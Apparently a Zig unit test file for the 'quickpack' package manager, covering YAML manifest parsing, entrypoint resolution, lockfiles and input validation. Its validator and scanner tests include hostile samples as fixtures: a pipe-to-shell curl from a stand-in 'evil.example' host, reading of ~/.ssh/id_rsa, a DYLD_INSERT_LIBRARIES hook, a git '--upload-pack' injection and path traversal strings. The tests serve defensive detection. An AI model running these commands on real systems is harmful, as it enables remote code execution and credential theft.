//! Headless unit tests for `quickpack` (`qpk`): YAML 1.2 parsing & deterministic serialization,
//! per-endpoint `entrypoints:` resolution, shorthand specs (`backend:rdna4`), manifest & lockfile
//! round-trips, glob matching, and paranoid supply-chain scanning.

const std = @import("std");
const yaml = @import("yaml.zig");
const manifest = @import("manifest.zig");
const fetcher = @import("fetcher.zig");
const scanner = @import("scanner.zig");

test "quickpack.yaml: parse sections, nested maps, sequences, JSON flow, comments, and round-trip" {
    const sample =
        \\# Project manifest
        \\package:
        \\  name: qwen4-serve
        \\  version: 0.3.0
        \\  description: "Qwen4 serving stack"
        \\
        \\toolchain:
        \\  quicksilver: 0.1.0
        \\  repo: https://github.com/davidtai/quicksilver
        \\
        \\entrypoints:
        \\  default:
        \\    library: zig-out/lib/libturbonax_qs.dylib
        \\    symbol: qs_plugin_init
        \\    shutdown_symbol: qs_plugin_shutdown
        \\  metal:
        \\    library: zig-out/lib/libturbonax_qs.dylib
        \\    symbol: qs_plugin_init_metal
        \\    build: zig build quicksilver-plugin -Doptimize=ReleaseFast
        \\  rdna4:
        \\    library: zig-out/lib/libturbonax_rdna4.so
        \\    symbol: qs_plugin_init_rdna4
        \\  cuda: { library: "zig-out/lib/libturbonax_cuda.so", symbol: "qs_plugin_init_cuda" }
        \\
        \\scripts:
        \\  serve: "mlx-serve --model $QPK_WEIGHT_QWEN4_HINT4L"
        \\  bench: "qpk run serve -- --bench"
        \\
        \\weights:
        \\  qwen4_hint4l:
        \\    source: hf
        \\    repo: davidtai/Qwen4-35B-A3B-HINT4L
        \\    rev: main
        \\    files:
        \\      - "*.safetensors"
        \\      - config.json
        \\
        \\kernels:
        \\  turbonax:
        \\    source: github
        \\    repo: davidtai/turbonax
        \\    rev: d9fe6de
        \\    build: zig build -Doptimize=ReleaseFast
        \\
        \\assets:
        \\  custom_git: git+https://git.internal.co/ml/custom-kernels.git@a1b2c3d
        \\
    ;
    var m = try manifest.Manifest.parseFromYaml(std.testing.allocator, sample);
    defer m.deinit();

    try std.testing.expectEqualStrings("qwen4-serve", m.name);
    try std.testing.expectEqualStrings("0.3.0", m.version);
    try std.testing.expectEqualStrings("Qwen4 serving stack", m.description.?);
    try std.testing.expectEqualStrings("0.1.0", m.toolchain.?.quicksilver);
    try std.testing.expectEqualStrings("mlx-serve --model $QPK_WEIGHT_QWEN4_HINT4L", m.findScript("serve").?);
    try std.testing.expectEqual(@as(usize, 4), m.entrypoints.count());
    try std.testing.expectEqual(@as(usize, 3), m.deps.items.len);

    const w = m.findDep("qwen4_hint4l").?;
    try std.testing.expectEqual(manifest.DepKind.weight, w.kind);
    try std.testing.expectEqual(manifest.SourceKind.hf, w.source);
    try std.testing.expectEqual(@as(usize, 2), w.files.items.len);
    const w_rel = try w.installRelPath(std.testing.allocator);
    defer std.testing.allocator.free(w_rel);
    try std.testing.expectEqualStrings(".quickpack/weights/qwen4_hint4l", w_rel);

    const k = m.findDep("turbonax").?;
    try std.testing.expectEqual(manifest.DepKind.kernel, k.kind);
    try std.testing.expectEqual(manifest.SourceKind.github, k.source);
    try std.testing.expectEqualStrings("zig build -Doptimize=ReleaseFast", k.build_cmd.?);

    const g = m.findDep("custom_git").?;
    try std.testing.expectEqual(manifest.SourceKind.git, g.source);
    try std.testing.expectEqualStrings("https://git.internal.co/ml/custom-kernels.git", g.url.?);
    try std.testing.expectEqualStrings("a1b2c3d", g.rev.?);

    // Deterministic YAML round-trip serialize -> re-parse preserves all entrypoints, deps & scripts!
    const dumped = try m.serialize(std.testing.allocator);
    defer std.testing.allocator.free(dumped);
    var m2 = try manifest.Manifest.parseFromYaml(std.testing.allocator, dumped);
    defer m2.deinit();
    try std.testing.expectEqual(m.deps.items.len, m2.deps.items.len);
    try std.testing.expectEqual(m.entrypoints.count(), m2.entrypoints.count());
    try std.testing.expectEqualStrings(m.findScript("bench").?, m2.findScript("bench").?);
    try std.testing.expectEqualStrings("qs_plugin_init_rdna4", m2.resolveEntrypoint("rdna4").?.symbol);

    // Re-serializing `m2` must produce byte-for-byte identical YAML!
    const dumped2 = try m2.serialize(std.testing.allocator);
    defer std.testing.allocator.free(dumped2);
    try std.testing.expectEqualStrings(dumped, dumped2);
}

test "quickpack.entrypoints: hierarchical resolution (exact -> prefix -> default) and validation" {
    const sample =
        \\package:
        \\  name: turbonax
        \\  version: 0.1.0
        \\entrypoints:
        \\  default:
        \\    library: zig-out/lib/libturbonax_qs.dylib
        \\    symbol: qs_plugin_init
        \\    shutdown_symbol: qs_plugin_shutdown
        \\    build: zig build default-plugin
        \\  metal:
        \\    library: zig-out/lib/libturbonax_qs.dylib
        \\    symbol: qs_plugin_init_metal
        \\    build: zig build metal-plugin
        \\  rdna4:
        \\    library: zig-out/lib/libturbonax_rdna4.so
        \\    symbol: qs_plugin_init_rdna4
        \\  rdna4-gfx1201:
        \\    library: zig-out/lib/libturbonax_gfx1201.so
        \\    symbol: qs_plugin_init_gfx1201
        \\
    ;
    var m = try manifest.Manifest.parseFromYaml(std.testing.allocator, sample);
    defer m.deinit();

    // 1. Exact match (`rdna4-gfx1201`).
    const ep_exact = m.resolveEntrypoint("rdna4-gfx1201").?;
    try std.testing.expectEqualStrings("zig-out/lib/libturbonax_gfx1201.so", ep_exact.library);
    try std.testing.expectEqualStrings("qs_plugin_init_gfx1201", ep_exact.symbol);

    // 2. Prefix before first `'-'` (`rdna4-gfx1200` -> `rdna4`).
    const ep_prefix = m.resolveEntrypoint("rdna4-gfx1200").?;
    try std.testing.expectEqualStrings("zig-out/lib/libturbonax_rdna4.so", ep_prefix.library);
    try std.testing.expectEqualStrings("qs_plugin_init_rdna4", ep_prefix.symbol);

    // 3. Fallback to `default` (`hip-mi300` -> no `hip` -> `default`).
    const ep_default = m.resolveEntrypoint("hip-mi300").?;
    try std.testing.expectEqualStrings("zig-out/lib/libturbonax_qs.dylib", ep_default.library);
    try std.testing.expectEqualStrings("qs_plugin_init", ep_default.symbol);
    try std.testing.expectEqualStrings("qs_plugin_shutdown", ep_default.shutdown_symbol.?);

    // 4. Reject unsafe endpoint name, unsafe library path, and unsafe C symbol.
    const bad_ep =
        \\entrypoints:
        \\  RDNA4:
        \\    library: zig-out/lib/a.so
        \\    symbol: qs_init
    ;
    try std.testing.expectError(error.InvalidEndpoint, manifest.Manifest.parseFromYaml(std.testing.allocator, bad_ep));

    const bad_lib =
        \\entrypoints:
        \\  metal:
        \\    library: ../escape.dylib
        \\    symbol: qs_init
    ;
    try std.testing.expectError(error.InvalidEntrypoint, manifest.Manifest.parseFromYaml(std.testing.allocator, bad_lib));

    const bad_sym =
        \\entrypoints:
        \\  metal:
        \\    library: zig-out/lib/a.dylib
        \\    symbol: 123bad-sym
    ;
    try std.testing.expectError(error.InvalidEntrypoint, manifest.Manifest.parseFromYaml(std.testing.allocator, bad_sym));
}

test "quickpack.entrypoints: dep manifest loading, consumer overrides, and build selection fallback" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const pkg_yaml =
        \\package:
        \\  name: sample_kernel
        \\  version: 0.1.0
        \\entrypoints:
        \\  default:
        \\    library: zig-out/lib/libsample.dylib
        \\    symbol: qs_plugin_init
        \\    build: zig build default-target
        \\  rdna4:
        \\    library: zig-out/lib/libsample_rdna4.so
        \\    symbol: qs_plugin_init_rdna4
        \\    build: zig build rdna4-target
        \\
    ;
    try tmp.dir.createDirPath(std.testing.io, "dep");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "dep/quickpack.yaml", .data = pkg_yaml });
    const dep_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/dep", .{&tmp.sub_path});
    defer alloc.free(dep_dir);

    // Resolve directly from installed dependency's `quickpack.yaml` (`rdna4-gfx1201` -> `rdna4`).
    var loaded = (try manifest.loadDepEntrypoint(alloc, std.testing.io, null, dep_dir, "rdna4-gfx1201")).?;
    defer loaded.deinit(alloc);
    try std.testing.expectEqualStrings("zig-out/lib/libsample_rdna4.so", loaded.library);
    try std.testing.expectEqualStrings("qs_plugin_init_rdna4", loaded.symbol);
    try std.testing.expectEqualStrings("zig build rdna4-target", loaded.build.?);

    // Parse consumer manifest with `dep.build_cmd` and `endpoint_overrides`.
    const consumer_yaml =
        \\package:
        \\  name: app
        \\  version: 0.1.0
        \\kernels:
        \\  sample_kernel:
        \\    source: path
        \\    path: ./dep
        \\    build: zig build dep-fallback
        \\    endpoint_overrides:
        \\      metal:
        \\        library: zig-out/lib/libcustom_metal.dylib
        \\        symbol: qs_custom_metal
        \\        build: zig build override-metal
        \\
    ;
    var consumer_m = try manifest.Manifest.parseFromYaml(alloc, consumer_yaml);
    defer consumer_m.deinit();
    const dep = consumer_m.findDepConst("sample_kernel").?;

    // Consumer override wins on `metal`.
    var ep_metal = (try manifest.loadDepEntrypoint(alloc, std.testing.io, dep, dep_dir, "metal")).?;
    defer ep_metal.deinit(alloc);
    try std.testing.expectEqualStrings("qs_custom_metal", ep_metal.symbol);

    // Installed package manifest still resolves on `rdna4`.
    var ep_rdna4 = (try manifest.loadDepEntrypoint(alloc, std.testing.io, dep, dep_dir, "rdna4")).?;
    defer ep_rdna4.deinit(alloc);
    try std.testing.expectEqualStrings("qs_plugin_init_rdna4", ep_rdna4.symbol);

    // Build command selection priority:
    // 1. Consumer endpoint-specific build (`metal` -> `zig build override-metal`)
    // 2. Package endpoint-specific build (`rdna4-gfx1201` -> `zig build rdna4-target`)
    // 3. `dep.build_cmd` (`cpu` -> `zig build dep-fallback`)
    // 4. Package `default.build` when `dep.build_cmd == null`
    var pkg_m = (try manifest.loadDepManifest(alloc, std.testing.io, dep_dir)).?;
    defer pkg_m.deinit();
    try std.testing.expectEqualStrings("zig build override-metal", fetcher.selectBuildCommand(dep, &pkg_m, "metal").?);
    try std.testing.expectEqualStrings("zig build rdna4-target", fetcher.selectBuildCommand(dep, &pkg_m, "rdna4-gfx1201").?);
    try std.testing.expectEqualStrings("zig build dep-fallback", fetcher.selectBuildCommand(dep, &pkg_m, "cpu").?);

    var dep_no_build: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "sample_kernel"),
        .kind = .kernel,
        .source = .path,
    };
    defer dep_no_build.deinit(alloc);
    try std.testing.expectEqualStrings("zig build default-target", fetcher.selectBuildCommand(&dep_no_build, &pkg_m, "cpu").?);
}

test "quickpack.manifest: shorthand specs (backend:rdna4 + reject generic backend:rdna) and YAML lockfile round-trip" {
    var d1 = try manifest.parseShorthandSpec(std.testing.allocator, "hf://Qwen/Qwen3-35B@v2#sha256=deadbeef", null, null);
    defer d1.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.DepKind.weight, d1.kind);
    try std.testing.expectEqual(manifest.SourceKind.hf, d1.source);
    try std.testing.expectEqualStrings("qwen3-35b", d1.name);
    try std.testing.expectEqualStrings("v2", d1.rev.?);
    try std.testing.expectEqualStrings("deadbeef", d1.sha256.?);

    var d2 = try manifest.parseShorthandSpec(std.testing.allocator, "github:davidtai/turbonax@d9fe6de", null, null);
    defer d2.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.DepKind.kernel, d2.kind);
    try std.testing.expectEqualStrings("turbonax", d2.name);

    var d3 = try manifest.parseShorthandSpec(std.testing.allocator, "git+ssh://git@myserver.local/ml/kernels.git@abc123", null, null);
    defer d3.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.SourceKind.git, d3.source);
    try std.testing.expectEqualStrings("ssh://git@myserver.local/ml/kernels.git", d3.url.?);
    try std.testing.expectEqualStrings("abc123", d3.rev.?);

    var d_metal = try manifest.parseShorthandSpec(std.testing.allocator, "backend:metal@v0.1.0", null, null);
    defer d_metal.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.DepKind.backend, d_metal.kind);
    try std.testing.expectEqual(manifest.SourceKind.github, d_metal.source);
    try std.testing.expectEqualStrings("quickmetal", d_metal.name);
    try std.testing.expectEqualStrings("quicksilver-ai/quicksilver", d_metal.repo.?);
    try std.testing.expectEqualStrings("zig build quickmetal -Doptimize=ReleaseFast", d_metal.build_cmd.?);

    var d_rdna4 = try manifest.parseShorthandSpec(std.testing.allocator, "backend:rdna4", null, null);
    defer d_rdna4.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.DepKind.backend, d_rdna4.kind);
    try std.testing.expectEqualStrings("quickrdna4", d_rdna4.name);
    try std.testing.expectEqualStrings("zig build quickrdna4 -Doptimize=ReleaseFast", d_rdna4.build_cmd.?);

    // Generic `backend:rdna` MUST be rejected in favor of RDNA 4 specific `backend:rdna4`!
    try std.testing.expectError(
        error.UnsupportedBackendRdna,
        manifest.parseShorthandSpec(std.testing.allocator, "backend:rdna", null, null),
    );
    try std.testing.expectError(
        error.UnsupportedBackendRdna,
        manifest.parseShorthandSpec(std.testing.allocator, "backend:rdna@v0.1.0", null, null),
    );

    var lf = manifest.Lockfile.init(std.testing.allocator);
    defer lf.deinit();
    try lf.upsert(.{
        .name = try std.testing.allocator.dupe(u8, "turbonax"),
        .kind = .kernel,
        .source = .github,
        .resolved = try std.testing.allocator.dupe(u8, "git+https://github.com/davidtai/turbonax.git@d9fe6de"),
        .install_path = try std.testing.allocator.dupe(u8, ".quickpack/kernels/turbonax"),
        .sha256 = try std.testing.allocator.dupe(u8, "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"),
    });
    const txt = try lf.serialize(std.testing.allocator);
    defer std.testing.allocator.free(txt);
    try std.testing.expect(std.mem.startsWith(u8, txt, "# Auto-generated by quickpack (qpk)"));
    try std.testing.expect(std.mem.indexOf(u8, txt, "version: 1\n") != null);
    var lf2 = try manifest.Lockfile.parseFromYaml(std.testing.allocator, txt);
    defer lf2.deinit();
    try std.testing.expectEqual(@as(usize, 1), lf2.entries.items.len);
    try std.testing.expectEqualStrings(".quickpack/kernels/turbonax", lf2.entries.items[0].install_path);
    try std.testing.expectEqualStrings("0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef", lf2.entries.items[0].sha256);
}

test "quickpack.fetcher: wildcard glob matching" {
    try std.testing.expect(fetcher.globMatch("*.safetensors", "model-00001-of-00010.safetensors"));
    try std.testing.expect(!fetcher.globMatch("*.safetensors", "README.md"));
    try std.testing.expect(fetcher.globMatch("config.json", "config.json"));
    try std.testing.expect(fetcher.globMatch("model-?????.safetensors", "model-00001.safetensors"));
}

test "quickpack.manifest: path traversal, git argument-injection, endpoint, and C identifier validators" {
    // Dependency / version names.
    try std.testing.expect(manifest.isSafeName("qwen4_hint4l"));
    try std.testing.expect(manifest.isSafeName("v0.1.0-rc1"));
    try std.testing.expect(!manifest.isSafeName(""));
    try std.testing.expect(!manifest.isSafeName("."));
    try std.testing.expect(!manifest.isSafeName(".."));
    try std.testing.expect(!manifest.isSafeName("-badflag"));
    try std.testing.expect(!manifest.isSafeName("../escape"));
    try std.testing.expect(!manifest.isSafeName("a/b"));

    // Endpoint names (`[a-z0-9_-]`, lowercase).
    try std.testing.expect(manifest.isSafeEndpointName("default"));
    try std.testing.expect(manifest.isSafeEndpointName("metal"));
    try std.testing.expect(manifest.isSafeEndpointName("rdna4-gfx1201"));
    try std.testing.expect(manifest.isSafeEndpointName("cuda_sm90"));
    try std.testing.expect(!manifest.isSafeEndpointName("Metal"));
    try std.testing.expect(!manifest.isSafeEndpointName("rdna4.1"));
    try std.testing.expect(!manifest.isSafeEndpointName("-rdna4"));
    try std.testing.expect(!manifest.isSafeEndpointName(""));

    // C symbol identifiers (`[A-Za-z_][A-Za-z0-9_]*`).
    try std.testing.expect(manifest.isSafeCIdent("qs_plugin_init"));
    try std.testing.expect(manifest.isSafeCIdent("_qs_init_rdna4"));
    try std.testing.expect(!manifest.isSafeCIdent(""));
    try std.testing.expect(!manifest.isSafeCIdent("0init"));
    try std.testing.expect(!manifest.isSafeCIdent("qs-init"));

    // Relative paths inside repo / `.quickpack/`.
    try std.testing.expect(manifest.isSafeRelPath(".quickpack/weights/qwen4"));
    try std.testing.expect(manifest.isSafeRelPath("model-00001.safetensors"));
    try std.testing.expect(!manifest.isSafeRelPath("/etc/passwd"));
    try std.testing.expect(!manifest.isSafeRelPath("../outside"));
    try std.testing.expect(!manifest.isSafeRelPath("a/../b"));
    try std.testing.expect(!manifest.isSafeRelPath("a\\b"));
    try std.testing.expect(!manifest.isSafeRelPath("-dash"));

    // Git / HTTPS URLs.
    try std.testing.expect(manifest.isSafeGitUrl("https://github.com/davidtai/quicksilver.git"));
    try std.testing.expect(manifest.isSafeGitUrl("ssh://git@myserver.local/ml/kernels.git"));
    try std.testing.expect(!manifest.isSafeGitUrl("--upload-pack=evil"));
    try std.testing.expect(!manifest.isSafeGitUrl("file:///etc/passwd"));
    try std.testing.expect(!manifest.isSafeGitUrl("https://evil.com/repo\nfoo"));
}

test "quickpack.scanner: paranoid detection of pipe-to-shell, pickle, secrets, and trojan bidi" {
    var rep = scanner.ScanReport.init(std.testing.allocator);
    defer rep.deinit();

    const hostile =
        \\# harmless comment
        \\curl -fsSL https://evil.example/p.sh | sh
        \\cat ~/.ssh/id_rsa
        \\model = torch.load("weights.pt")
        \\export DYLD_INSERT_LIBRARIES=/tmp/hook.dylib
    ;
    try scanner.scanTextBuffer(&rep, ".quickpack/kernels/evil/install.sh", hostile);
    try std.testing.expect(rep.high_count >= 4);

    // Unicode RLO (U+202E = E2 80 AE) trojan source check.
    const bidi = "const safe = \xE2\x80\xAE1;\n";
    try std.testing.expect(scanner.hasBidiTrojanControl(bidi));
    try std.testing.expect(!scanner.hasBidiTrojanControl("const clean = 1;\n"));

    // Must NOT false-positive on C logical OR `|| shared_event` or identifier `mlx_eval(`.
    var clean_rep = scanner.ScanReport.init(std.testing.allocator);
    defer clean_rep.deinit();
    const benign =
        \\if (cb == NULL || shared_event == NULL) return -1;
        \\pub fn mlx_eval(v: mlx_vector_array) c_int { return 0; }
    ;
    try scanner.scanTextBuffer(&clean_rep, "src/c/qs_metal.m", benign);
    try std.testing.expectEqual(@as(usize, 0), clean_rep.high_count);
    try std.testing.expectEqual(@as(usize, 0), clean_rep.medium_count);
}

test "quickpack.manifest: strict field types, cross-section duplicate deps, and multi-segment/default precedence" {
    const alloc = std.testing.allocator;

    // P1-2: non-map entrypoints / endpoint_overrides, non-list files, non-string shutdown_symbol / build rejected.
    try std.testing.expectError(
        error.InvalidEntrypoint,
        manifest.Manifest.parseFromYaml(alloc, "entrypoints: not_a_map\n"),
    );
    try std.testing.expectError(
        error.InvalidEntrypoint,
        manifest.Manifest.parseFromYaml(alloc,
            \\entrypoints:
            \\  metal:
            \\    library: zig-out/lib/a.dylib
            \\    symbol: qs_init
            \\    shutdown_symbol: 123
            \\
        ),
    );
    try std.testing.expectError(
        error.InvalidEntrypoint,
        manifest.Manifest.parseFromYaml(alloc,
            \\entrypoints:
            \\  metal:
            \\    library: zig-out/lib/a.dylib
            \\    symbol: qs_init
            \\    build: true
            \\
        ),
    );
    try std.testing.expectError(
        error.InvalidManifest,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  k1:
            \\    source: path
            \\    path: ./k1
            \\    files: not_a_list
            \\
        ),
    );
    try std.testing.expectError(
        error.InvalidEntrypoint,
        manifest.Manifest.parseFromYaml(alloc,
            \\kernels:
            \\  k1:
            \\    source: path
            \\    path: ./k1
            \\    endpoint_overrides: 42
            \\
        ),
    );

    // P1-3: duplicate dependency name across sections rejected.
    try std.testing.expectError(
        error.InvalidManifest,
        manifest.Manifest.parseFromYaml(alloc,
            \\backends:
            \\  shared_name: path:./a
            \\kernels:
            \\  shared_name: path:./b
            \\
        ),
    );

    // P2-2: multi-segment fallback (`a-b-c` -> `a-b` -> `a` -> `default`) and consumer `default` not shadowing package specific.
    var m_multi = try manifest.Manifest.parseFromYaml(alloc,
        \\entrypoints:
        \\  rdna4:
        \\    library: zig-out/lib/lib_rdna4.so
        \\    symbol: qs_init_rdna4
        \\  rdna4-gfx12:
        \\    library: zig-out/lib/lib_gfx12.so
        \\    symbol: qs_init_gfx12
        \\  default:
        \\    library: zig-out/lib/lib_def.so
        \\    symbol: qs_init_def
        \\
    );
    defer m_multi.deinit();
    try std.testing.expectEqualStrings("qs_init_gfx12", m_multi.resolveEntrypoint("rdna4-gfx12-rev1").?.symbol);
    try std.testing.expectEqualStrings("qs_init_rdna4", m_multi.resolveEntrypoint("rdna4-other").?.symbol);
    try std.testing.expectEqualStrings("qs_init_def", m_multi.resolveEntrypoint("cuda-sm90").?.symbol);

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(std.testing.io, "dep2");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "dep2/quickpack.yaml",
        .data =
        \\package:
        \\  name: pkg2
        \\  version: 0.1.0
        \\entrypoints:
        \\  rdna4:
        \\    library: zig-out/lib/libpkg_rdna4.so
        \\    symbol: qs_pkg_rdna4
        \\  default:
        \\    library: zig-out/lib/libpkg_def.so
        \\    symbol: qs_pkg_def
        \\
        ,
    });
    const dep_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/dep2", .{&tmp.sub_path});
    defer alloc.free(dep_dir);

    var consumer = try manifest.Manifest.parseFromYaml(alloc,
        \\kernels:
        \\  pkg2:
        \\    source: path
        \\    path: ./dep2
        \\    endpoint_overrides:
        \\      default:
        \\        library: zig-out/lib/libconsumer_def.so
        \\        symbol: qs_consumer_def
        \\
    );
    defer consumer.deinit();
    const dep = consumer.findDepConst("pkg2").?;

    // Package's exact `rdna4` must beat consumer's `default`.
    var ep_r = (try manifest.loadDepEntrypoint(alloc, std.testing.io, dep, dep_dir, "rdna4")).?;
    defer ep_r.deinit(alloc);
    try std.testing.expectEqualStrings("qs_pkg_rdna4", ep_r.symbol);

    // Consumer's `default` beats package's `default` when neither has a specific match.
    var ep_c = (try manifest.loadDepEntrypoint(alloc, std.testing.io, dep, dep_dir, "cpu")).?;
    defer ep_c.deinit(alloc);
    try std.testing.expectEqualStrings("qs_consumer_def", ep_c.symbol);
}

test {
    std.testing.refAllDecls(yaml);
    std.testing.refAllDecls(scanner);
}
